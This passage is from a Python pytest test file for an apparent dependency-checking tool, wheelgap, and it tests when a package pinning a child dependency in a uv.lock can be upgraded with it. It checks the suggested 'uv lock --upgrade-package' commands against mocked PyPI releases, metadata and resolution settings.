    "app_requires,tail",
    [
        (None, ""),  # the project doesn't name parentpkg
        ('[{ name = "parentpkg", specifier = ">=1" }]', ""),  # a lower bound lets uv move it
        ('[{ name = "parentpkg", specifier = ">=1,!=1.5" }]', ""),
        # exclude-newer-package = false takes parentpkg out of the lock's exclude-newer
        (
            None,
            '\n[options]\nexclude-newer = "2030-01-01T00:00:00Z"\n\n'
            "[options.exclude-newer-package]\nparentpkg = false\nchildpkg = false\n",
        ),
        # the default resolution settings, written out
        (
            None,
            '\n[options]\nresolution-mode = "highest"\nprerelease-mode = "if-necessary-or-explicit"\n'
            'fork-strategy = "requires-python"\n',
        ),
    ],
)
def test_fix_uv_lock_held_back_parent_upgraded_with_it(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, app_requires, tail
):
    # #687: a parent from PyPI that the project doesn't pin to one release, whose newest release lets childpkg 2.0 in,
    # goes into the same uv lock command; the check line still names the release to land on.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    parent_on_pypi(monkeypatch, meta)
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=app_requires, tail=tail), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    # parentpkg's releases come from PyPI's JSON, and 2.0's requirements from its wheel's METADATA
    assert f"{pypi.index_url()}/parentpkg/json" in fake_pypi
    assert f"{PYPI_FILES}/{PARENT_NEW_WHEEL}.metadata" in meta.calls
    assert HELD_WIN not in out
    assert "childpkg 1.0 -> 2.0: win-arm64 (parentpkg requires childpkg==1.0, so upgrade parentpkg with it)" in out
    assert "uv lock --upgrade-package childpkg --upgrade-package parentpkg" in out
    assert (
        "(parentpkg too, as its requirement holds back childpkg: uv picks its release), so check that it's at least "
        "childpkg==2.0"
    ) in out
    assert "1 can be fixed by upgrading to an official release" in out
    _, data, _ = gap_wheels_json(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    fix = next(p for p in data["packages"] if p["name"] == "childpkg")["fix"]["win-arm64"]
    assert fix["kind"] == "upgrade" and fix["version"] == "2.0"
    assert "--upgrade-package childpkg --upgrade-package parentpkg" in fix["how"]
    assert data["fix_summary"]["upgrade"] == 1 and data["fix_summary"]["none"] == 0
    (step,) = data["fix_commands"]  # the structured command upgrades both too (#932)
    assert step["command"] == ["uv", "lock", "--upgrade-package", "childpkg", "--upgrade-package", "parentpkg"]
    assert step["expect"] == [{"package": "childpkg", "at_least": "2.0", "targets": ["win-arm64"]}]


@pytest.mark.parametrize(
    "app_requires,tail",
    [
        ('[{ name = "parentpkg", specifier = "==1.0" }]', ""),  # the project pins it
        ('[{ name = "parentpkg", specifier = "===1.0" }]', ""),
        ('[{ name = "parentpkg", specifier = "==1.*" }]', ""),
        # a pin under a marker that doesn't hold here still counts: anything unsure stays held
        ('[{ name = "parentpkg", specifier = "==1.0", marker = "sys_platform == \'linux\'" }]', ""),
        (None, '\n[manifest]\nconstraints = [{ name = "parentpkg", specifier = "==1.0" }]\n'),
        (None, '\n[manifest]\noverrides = [{ name = "parentpkg", specifier = "==1.0" }]\n'),
        # a root's own requirements recorded in the lock's [manifest]: its requirements, or a dependency group of a
        # pyproject.toml with [dependency-groups] and no [project] table
        (None, '\n[manifest]\nrequirements = [{ name = "parentpkg", specifier = "==1.0" }]\n'),
        (None, '\n[manifest.dependency-groups]\ndev = [{ name = "parentpkg", specifier = "==1.0" }]\n'),
        # uv uses requirements declared in [tool.uv] dependency-metadata for every release of it
        (None, '\n[[manifest.dependency-metadata]]\nname = "parentpkg"\nrequires-dist = ["childpkg==1.0"]\n'),
        # ... and for another package, whose declared requirements may hold childpkg or parentpkg back unseen
        (None, '\n[[manifest.dependency-metadata]]\nname = "otherpkg"\nrequires-dist = ["childpkg==1.0"]\n'),
        # uv's lowest resolution modes keep the lowest release of the holder its constraints allow, so naming it in
        # --upgrade-package doesn't move it
        (None, '\n[options]\nresolution-mode = "lowest-direct"\n'),
        (None, '\n[options]\nresolution-mode = "lowest"\n'),
        # the `fewest` fork strategy may keep the release already locked for another Python
        (None, '\n[options]\nfork-strategy = "fewest"\n'),
        # `allow` may pick a pre-release, whose requirements wheelgap doesn't look up
        (None, '\n[options]\nprerelease-mode = "allow"\n'),
        # ... as may a specifier that asks for one
        ('[{ name = "parentpkg", specifier = ">=2.0b1" }]', ""),
    ],
)
def test_fix_uv_lock_held_back_parent_pinned_stays_held(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, app_requires, tail
):
    # #687: a parent the project pins to one release (a constraint or override too) can't be upgraded
    # by name, so the gap stays under "No fix yet", naming it, though its newest release would let childpkg 2.0 in.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    parent_on_pypi(monkeypatch, meta)
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=app_requires, tail=tail), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert f"{HELD_WIN} (its 2.0 has the wheel, but parentpkg requires childpkg==1.0:" in out
    assert "--upgrade-package parentpkg" not in out


def test_fix_uv_lock_held_back_parent_from_a_source_tree_stays_held(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch
):
    # #687: upgrading a path dependency by name doesn't change its requirements, so its hold stays, pin or not.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    tree = '\n[package.metadata]\nrequires-dist = [{ name = "childpkg", specifier = "==1.0" }]\n'
    lock = held_lock(
        app_requires=None, parent_source='{ directory = "libs/parentpkg" }', parent_wheels=None, parent_extra=tree
    )
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert f"{HELD_WIN} (its 2.0 has the wheel, but parentpkg requires childpkg==1.0:" in out
    assert "--upgrade-package parentpkg" not in out


@pytest.mark.parametrize("specifier,held", [("==1.0", True), ("<2", True), (">=1", False)])
def test_fix_uv_lock_held_back_parent_pinned_by_another_locked_package(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, specifier, held
):
    # #687: app -> libdir (a path dependency) -> parentpkg -> childpkg. libdir's own requirement on parentpkg, read from
    # the lock, counts: a pin keeps uv from moving it, and <2 leaves only 1.0, which pins childpkg; >=1 allows 2.0.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    libdir = (
        '\n[[package]]\nname = "libdir"\nversion = "0.1.0"\nsource = { directory = "libs/libdir" }\n'
        'dependencies = [{ name = "parentpkg" }]\n\n[package.metadata]\n'
        f'requires-dist = [{{ name = "parentpkg", specifier = "{specifier}" }}]\n'
    )
    lock = held_lock(app_deps='[{ name = "libdir" }]', app_requires='[{ name = "libdir" }]', tail=libdir)
    parent_on_pypi(monkeypatch, meta)
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert (HELD_WIN in out) is held
    assert ("--upgrade-package childpkg --upgrade-package parentpkg" in out) is not held


@pytest.mark.parametrize(
    "app_requires,capper,marker,held",
    [
        # uv 0.13.1 applies a bound on parentpkg when it picks the release, whoever writes it and whatever its marker
        # (it doesn't fork the lock for a bound alone): under <3 it picks 2.0, which lets childpkg 2.0 in
        (None, "<3", None, False),
        (None, "<3", "sys_platform == 'linux'", False),  # a dependent installed only on Linux
        (None, "<3", "python_full_version < '3.13'", False),
        (None, "<=2.0", None, False),
        ('[{ name = "parentpkg", specifier = "<3" }]', None, None, False),  # the project's own bound
        # without one it picks 3.0, which pins childpkg==1.0 again: the hold stays
        (None, None, None, True),
        # <2 leaves only 1.0, which pins it (on another platform too: uv locks every platform at once)
        (None, "<2", "sys_platform == 'linux'", True),
        ('[{ name = "parentpkg", specifier = "~=1.0" }]', None, None, True),
    ],
)
def test_fix_uv_lock_held_back_parent_bounds_apply_to_the_pick(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, app_requires, capper, marker, held
):
    # #687: parentpkg 1.0 and 3.0 pin childpkg==1.0, 2.0 lets it in. Checked with uv 0.13.1 on the same releases: uv
    # lock --upgrade-package childpkg --upgrade-package parentpkg moves both to 2.0 under capper's parentpkg<3, with
    # or without a marker on capper, and leaves childpkg at 1.0 (parentpkg 3.0) without it.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    meta.files["parentpkg-3.0-py3-none-any.whl.metadata"] = metadata("childpkg==1.0", version="3.0")
    releases = {
        "1.0": [on_pypi(PARENT_WHEEL)],
        "2.0": [on_pypi(PARENT_NEW_WHEEL)],
        "3.0": [on_pypi("parentpkg-3.0-py3-none-any.whl")],
    }
    parent_on_pypi(monkeypatch, meta, releases=releases)
    app_deps, tail = '[{ name = "parentpkg" }]', ""
    if capper is not None:
        where = "" if marker is None else f', marker = "{marker}"'
        app_deps = f'[{{ name = "parentpkg" }}, {{ name = "capper"{where} }}]'
        tail = (
            '\n[[package]]\nname = "capper"\nversion = "0.1.0"\nsource = { directory = "libs/capper" }\n'
            'dependencies = [{ name = "parentpkg" }]\n\n[package.metadata]\n'
            f'requires-dist = [{{ name = "parentpkg", specifier = "{capper}" }}]\n'
        )
    lock = held_lock(app_deps=app_deps, app_requires=app_requires, tail=tail).replace(
        'requires-python = ">=3.13"', 'requires-python = ">=3.12"'
    )
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert (HELD_WIN in out) is held
    assert ("uv lock --upgrade-package childpkg --upgrade-package parentpkg" in out) is not held
    assert (f"{PYPI_FILES}/{PARENT_NEW_WHEEL}.metadata" in meta.calls) is not held  # 2.0 is the pick


@pytest.mark.parametrize("body,held", [(None, True), (metadata("childpkg>=1", name="qpkg"), False)])
def test_fix_uv_lock_held_back_other_parent_unread_stays_held(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, body, held
):
    # #687: qpkg also requires childpkg. When its metadata can't be read it may hold childpkg at 1.0 as well, so
    # upgrading parentpkg alone isn't claimed to land 2.0; once it's read and leaves 2.0 open, the upgrade is given.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    if body is not None:
        meta.files["qpkg-1.0-py3-none-any.whl.metadata"] = body
    parent_on_pypi(monkeypatch, meta)
    qpkg = (
        '\n[[package]]\nname = "qpkg"\nversion = "1.0"\nsource = { registry = "https://pypi.org/simple" }\n'
        'dependencies = [{ name = "childpkg" }]\n'
        f'wheels = [{{ url = "{PYPI_FILES}/qpkg-1.0-py3-none-any.whl" }}]\n'
    )
    app_deps = '[{ name = "parentpkg" }, { name = "qpkg" }]'
    (tmp_path / "uv.lock").write_text(held_lock(app_deps=app_deps, app_requires=None, tail=qpkg), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert (HELD_WIN in out) is held
    assert ("--upgrade-package childpkg --upgrade-package parentpkg" in out) is not held


def test_fix_uv_lock_held_back_by_a_package_on_another_platform_stays_held(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch
):
    # #687: pkgy, installed only on Linux, pins childpkg==1.0. uv lock resolves for every platform at once, so
    # upgrading parentpkg alone may not let childpkg 2.0 in on Windows either: the hold stays.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    pkgy = (
        '\n[[package]]\nname = "pkgy"\nversion = "0.1.0"\nsource = { directory = "libs/pkgy" }\n'
        'dependencies = [{ name = "childpkg" }]\n\n[package.metadata]\n'
        'requires-dist = [{ name = "childpkg", specifier = "==1.0" }]\n'
    )
    app_deps = '[{ name = "parentpkg" }, { name = "pkgy", marker = "sys_platform == \'linux\'" }]'
    (tmp_path / "uv.lock").write_text(held_lock(app_deps=app_deps, app_requires=None, tail=pkgy), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert HELD_WIN in out
    assert "--upgrade-package parentpkg" not in out


@pytest.mark.parametrize(
    "requires,releases,held",
    [
        (("childpkg>=1",), None, False),  # parentpkg 2.0 lets childpkg 2.0 in
        (("childpkg==1.0",), None, True),  # no release of parentpkg does yet
        (("childpkg<2",), None, True),
        # under a marker that doesn't hold on win-arm64: still counts, as uv locks every platform at once
        (('childpkg==1.0; sys_platform == "linux"',), None, True),
        # 2.0 is yanked, so uv keeps 1.0, which pins childpkg==1.0
        (("childpkg>=1",), {"1.0": [on_pypi(PARENT_WHEEL)], "2.0": [on_pypi(PARENT_NEW_WHEEL, yanked=True)]}, True),
        # 3.0 is the newest, but it's a pre-release: uv picks 2.0
        (
            ("childpkg>=1",),
            {
                "1.0": [on_pypi(PARENT_WHEEL)],
                "2.0": [on_pypi(PARENT_NEW_WHEEL)],
                "3.0b1": [on_pypi("parentpkg-3.0b1-py3-none-any.whl")],
            },
            False,
        ),
    ],
)
def test_fix_uv_lock_held_back_parent_newest_release_decides(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, requires, releases, held
):
    # #687: the upgrade is claimed only when the release of parentpkg that uv would pick, looked up on PyPI, lets
    # childpkg 2.0 in; when none does yet, `uv lock --upgrade-package` would move nothing, so the hold stays.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    parent_on_pypi(monkeypatch, meta, *requires, releases=releases)
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=None), encoding="utf-8")
    _, out, err = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert (f"{HELD_WIN} (its 2.0 has the wheel, but parentpkg requires childpkg==1.0:" in out) is held
    assert ("uv lock --upgrade-package childpkg --upgrade-package parentpkg" in out) is not held
    assert "couldn't read the requirements" not in err
    _, data, _ = gap_wheels_json(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    cell = next(p for p in data["packages"] if p["name"] == "childpkg")["fix"]["win-arm64"]
    assert cell["kind"] == ("none" if held else "upgrade")
    assert (cell.get("reason") == "held_back") is held
    assert data["fix_summary"]["upgrade"] == (0 if held else 1)


@pytest.mark.parametrize(
    "lock_python,requires_python,held",
    [
        (">=3.13", ">=3.14", True),  # needs a newer Python than the target (and than the lock's)
        (">=3.12", "<3.13", True),  # admits the lock's lowest Python, but leaves the target's out
        # leaves out 3.12, which the lock covers: uv forks the lock by Python, and wheelgap doesn't follow a fork
        (">=3.12", ">=3.13", True),
        (">=3.13", ">=3.13", False),
    ],
)
def test_fix_uv_lock_held_back_parent_new_release_python(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, lock_python, requires_python, held
):
    # #687: parentpkg 2.0 lets childpkg 2.0 in, but its Requires-Python must admit the target's Python, and the
    # lowest Python the lock covers.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    releases = {
        "1.0": [on_pypi(PARENT_WHEEL)],
        "2.0": [on_pypi(PARENT_NEW_WHEEL, requires_python=requires_python)],
    }
    parent_on_pypi(monkeypatch, meta, releases=releases)
    lock = held_lock(app_requires=None).replace('requires-python = ">=3.13"', f'requires-python = "{lock_python}"')
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert (HELD_WIN in out) is held
    assert ("--upgrade-package parentpkg" in out) is not held


def test_fix_uv_lock_held_back_parent_newest_forks_by_python_stays_held(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch
):
    # #687: parentpkg 3.0 (Requires-Python >=3.13) pins childpkg==1.0 again, and 2.0 lets 2.0 in. The lock covers 3.12,
    # so uv 0.13.1 forks it by Python: parentpkg 2.0 below 3.13, 3.0 from 3.13, and childpkg stays at 1.0 everywhere
    # (3.0's pin holds it back on every side). wheelgap doesn't follow the fork: the hold stays.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    meta.files["parentpkg-3.0-py3-none-any.whl.metadata"] = metadata("childpkg==1.0", version="3.0")
    releases = {
        "1.0": [on_pypi(PARENT_WHEEL)],
        "2.0": [on_pypi(PARENT_NEW_WHEEL)],
        "3.0": [on_pypi("parentpkg-3.0-py3-none-any.whl", requires_python=">=3.13")],
    }
    parent_on_pypi(monkeypatch, meta, releases=releases)
    lock = held_lock(app_requires=None).replace('requires-python = ">=3.13"', 'requires-python = ">=3.12"')
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert HELD_WIN in out
    assert "--upgrade-package parentpkg" not in out


def test_fix_uv_lock_held_back_parent_skips_a_release_the_project_excludes(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch
):
    # #687: the project excludes parentpkg 2.5 (which pins childpkg==1.0), so uv picks 2.0: its requirements decide.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    meta.files["parentpkg-2.5-py3-none-any.whl.metadata"] = metadata("childpkg==1.0", version="2.5")
    releases = {
        "1.0": [on_pypi(PARENT_WHEEL)],
        "2.0": [on_pypi(PARENT_NEW_WHEEL)],
        "2.5": [on_pypi("parentpkg-2.5-py3-none-any.whl")],
    }
    parent_on_pypi(monkeypatch, meta, releases=releases)
    (tmp_path / "uv.lock").write_text(held_lock(app_requires='[{ name = "parentpkg", specifier = "!=2.5" }]'), "utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert "uv lock --upgrade-package childpkg --upgrade-package parentpkg" in out
    assert f"{PYPI_FILES}/{PARENT_NEW_WHEEL}.metadata" in meta.calls
    assert not [u for u in meta.calls if "parentpkg-2.5" in u]


@pytest.mark.parametrize(
    "requires,held",
    [
        # parentpkg 2.0 needs otherpkg>=2, but otherpkg is locked at 1.0 (here the project caps it <2): uv 0.13.1
        # keeps everything where it is, so the hold stays
        (("childpkg>=2", "otherpkg>=2"), True),
        (("childpkg>=2", 'otherpkg>=2; sys_platform == "linux"'), True),  # under any marker
        (("childpkg>=2", "otherpkg>=1"), False),
        (("childpkg>=2", "newpkg>=1"), False),  # a package the lock doesn't have: nothing to compare
    ],
)
def test_fix_uv_lock_held_back_parent_new_release_needs_other_upgrades(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, requires, held
):
    # #687: the release uv would pick must accept the locked release of every other package it requires.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    parent_on_pypi(monkeypatch, meta, *requires)
    otherpkg = (
        '\n[[package]]\nname = "otherpkg"\nversion = "1.0"\nsource = { registry = "https://pypi.org/simple" }\n'
        f'wheels = [{{ url = "{PYPI_FILES}/otherpkg-1.0-py3-none-any.whl" }}]\n'
    )
    lock = held_lock(
        app_deps='[{ name = "otherpkg" }, { name = "parentpkg" }]',
        app_requires='[{ name = "otherpkg", specifier = "<2" }, { name = "parentpkg" }]',
        tail=otherpkg,
    )
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert (HELD_WIN in out) is held
    assert ("--upgrade-package parentpkg" in out) is not held


def test_fix_uv_lock_held_back_parent_new_release_loses_a_wheel(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch
):
    # #687: parentpkg 1.0 has wheels for win-arm64 and musl-x86_64, 2.0 only for win-arm64: upgrading it would trade
    # childpkg's gap for parentpkg's on musl-x86_64, so the hold stays on both targets. With a musl wheel it's given.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    old_win, old_musl = "parentpkg-1.0-cp313-cp313-win_arm64.whl", "parentpkg-1.0-cp313-cp313-musllinux_1_2_x86_64.whl"
    new_win, new_musl = "parentpkg-2.0-cp313-cp313-win_arm64.whl", "parentpkg-2.0-cp313-cp313-musllinux_1_2_x86_64.whl"
    for wheel in (old_win, old_musl):
        meta.files[wheel + ".metadata"] = metadata("childpkg==1.0")
    for wheel in (new_win, new_musl):
        meta.files[wheel + ".metadata"] = metadata("childpkg>=1", version="2.0")
    wheels = f'[{{ url = "{PYPI_FILES}/{old_win}" }}, {{ url = "{PYPI_FILES}/{old_musl}" }}]'
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=None, parent_wheels=wheels), encoding="utf-8")
    targets = ("-p", "3.13", "-t", "win-arm64,musl-x86_64", "--fix")
    child_on_pypi(monkeypatch, meta)
    for new, held in (([new_win], True), ([new_win, new_musl], False)):
        releases = {"1.0": [on_pypi(old_win), on_pypi(old_musl)], "2.0": [on_pypi(w) for w in new]}
        monkeypatch.setitem(FAKE_INDEX, "parentpkg", releases)
        _, out, _ = run(capsys, str(tmp_path / "uv.lock"), *targets)
        assert ("rules out the newer release with a wheel for win-arm64, musl-x86_64" in out) is held
        assert ("--upgrade-package parentpkg" in out) is not held


@pytest.mark.parametrize(
    "served",
    [
        None,  # PyPI has no parentpkg project page: 404
        urllib.error.URLError("refused"),
        ValueError("no release list"),  # a mirror's answer without one
    ],
)
def test_fix_uv_lock_held_back_parent_lookup_fails_stays_held(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, served
):
    # #687: when parentpkg's releases can't be looked up, nothing shows a release of it lets childpkg 2.0 in.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    if served is not None:
        real = pypi.fetch_json

        def failing(url, *args, **kwargs):
            if url.endswith("/parentpkg/json"):
                raise served
            return real(url, *args, **kwargs)

        monkeypatch.setattr(pypi, "fetch_json", failing)
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=None), encoding="utf-8")
    _, out, err = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert (
        f"{HELD_WIN} (its 2.0 has the wheel, but parentpkg requires childpkg==1.0: upgrade or relax parentpkg first)"
        in out
    )
    assert "--upgrade-package parentpkg" not in out
    assert "couldn't read the requirements" not in err


def test_fix_uv_lock_held_back_parent_new_metadata_unread_stays_held(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch
):
    # #687: parentpkg 2.0's wheel metadata can't be read: its requirement on childpkg is unknown, so the hold stays,
    # without the note about the locked packages' requirements (the locked ones were read).
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    parent_on_pypi(monkeypatch, meta)
    del meta.files[PARENT_NEW_WHEEL + ".metadata"]
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=None), encoding="utf-8")
    _, out, err = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert HELD_WIN in out and "--upgrade-package parentpkg" not in out
    assert "couldn't read the requirements" not in err


@pytest.mark.parametrize(
    "options,held",
    [
        # parentpkg 2.0 was uploaded after its exclude-newer: uv can't pick it
        ('[options.exclude-newer-package]\nparentpkg = "2024-06-01T00:00:00Z"\nchildpkg = false\n', True),
        (
            '[options]\nexclude-newer = "2024-06-01T00:00:00Z"\n\n[options.exclude-newer-package]\nchildpkg = false\n',
            True,
        ),
        # ... before it: uv can
        ('[options.exclude-newer-package]\nparentpkg = "2025-06-01T00:00:00Z"\nchildpkg = false\n', False),
        ('[options]\nexclude-newer-span = "P1D"\n\n[options.exclude-newer-package]\nchildpkg = false\n', False),
    ],
)
def test_fix_uv_lock_held_back_parent_exclude_newer(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, options, held
):
    # #687: only parentpkg's releases uploaded before uv's exclude-newer for it count.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    releases = {
        "1.0": [on_pypi(PARENT_WHEEL, upload_time_iso_8601="2023-01-01T00:00:00.000000Z")],
        "2.0": [on_pypi(PARENT_NEW_WHEEL, upload_time_iso_8601="2025-01-01T00:00:00.000000Z")],
    }
    parent_on_pypi(monkeypatch, meta, releases=releases)
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=None, tail="\n" + options), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert (HELD_WIN in out) is held
    assert ("--upgrade-package parentpkg" in out) is not held


def test_fix_uv_lock_held_back_parent_exclude_newer_unknown_age_stays_held(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch
):
    # #687: a release file with no upload time under an exclude-newer: which release uv picks can't be told.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    parent_on_pypi(monkeypatch, meta)
    tail = '\n[options.exclude-newer-package]\nparentpkg = "2030-01-01T00:00:00Z"\nchildpkg = false\n'
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=None, tail=tail), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert HELD_WIN in out and "--upgrade-package parentpkg" not in out


@pytest.mark.parametrize(
    "file,settings,held",
    [
        ("pyproject.toml", 'fork-strategy = "fewest"', True),
        ("pyproject.toml", 'resolution = "lowest-direct"', True),
        ("pyproject.toml", 'prerelease = "allow"', True),
        ("uv.toml", 'fork-strategy = "fewest"', True),
        ("pyproject.toml", 'fork-strategy = "requires-python"', False),
        ("pyproject.toml", 'prerelease = "explicit"', False),
    ],
)
def test_fix_uv_lock_held_back_parent_project_resolution_settings(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, file, settings, held
):
    # #687: uv lock takes its resolution settings from the project too ([tool.uv], or a uv.toml), not only the lock's
    # [options]: one that changes which release of parentpkg uv picks keeps the hold.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    parent_on_pypi(monkeypatch, meta)
    project = '[project]\nname = "app"\nversion = "0.1.0"\nrequires-python = ">=3.13"\ndependencies = ["parentpkg"]\n'
    if file == "uv.toml":
        (tmp_path / "uv.toml").write_text(settings + "\n", encoding="utf-8")
    else:
        project += f"\n[tool.uv]\n{settings}\n"
    (tmp_path / "pyproject.toml").write_text(project, encoding="utf-8")
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=None), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert (HELD_WIN in out) is held
    assert ("--upgrade-package parentpkg" in out) is not held


def test_uv_parents_upgrade_needs_pypi(fake_pypi, meta, tmp_path, monkeypatch):
    """#687: the holder's releases are looked up only on PyPI, for a package from PyPI, and only when lookups are on:
    offline (nothing fetched), another index or a mirror, the hold stays, and nothing gets its name."""
    from wheelgap.sources import parse_uv_lock

    parent_on_pypi(monkeypatch, meta)
    target = build_targets(["3.13"], ["win-arm64"])[0]

    def upgrade(lock, **parents):
        (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
        source = parse_uv_lock(tmp_path / "uv.lock")
        source.kind = "uv"
        options = {"private": frozenset(), **parents}
        return fix.UvParents(**options).upgrade(source, "parentpkg", [], target, [target])

    assert upgrade(held_lock(app_requires=None)) == [("childpkg", ">=1", None)]
    fake_pypi.clear()
    meta.calls.clear()
    assert upgrade(held_lock(app_requires=None), private=None) is None  # offline: nothing is fetched
    other = held_lock(app_requires=None, parent_source='{ registry = "https://pypi.example/simple" }')
    assert upgrade(other) is None  # the holder comes from another index
    assert upgrade(held_lock(app_requires=None), private=frozenset({"parentpkg"})) is None  # kept private
    monkeypatch.setenv("WHEELGAP_INDEX_URL", "https://mirror.example/pypi")
    assert upgrade(held_lock(app_requires=None)) is None  # a mirror
    assert not [u for u in fake_pypi if "parentpkg" in u] and not meta.calls


@pytest.mark.parametrize(
    "kind,filename,argv",
    [
        ("uv", "uv.lock", ["uv", "lock", "--upgrade-package", "x"]),
        ("poetry", "poetry.lock", ["poetry", "update", "x"]),
        ("pdm", "pdm.lock", ["pdm", "update", "x"]),
        ("pylock", "pylock.toml", None),
        ("requirements", "requirements.txt", None),
        ("script", "example.py", None),
        ("pyproject", "pyproject.toml", None),
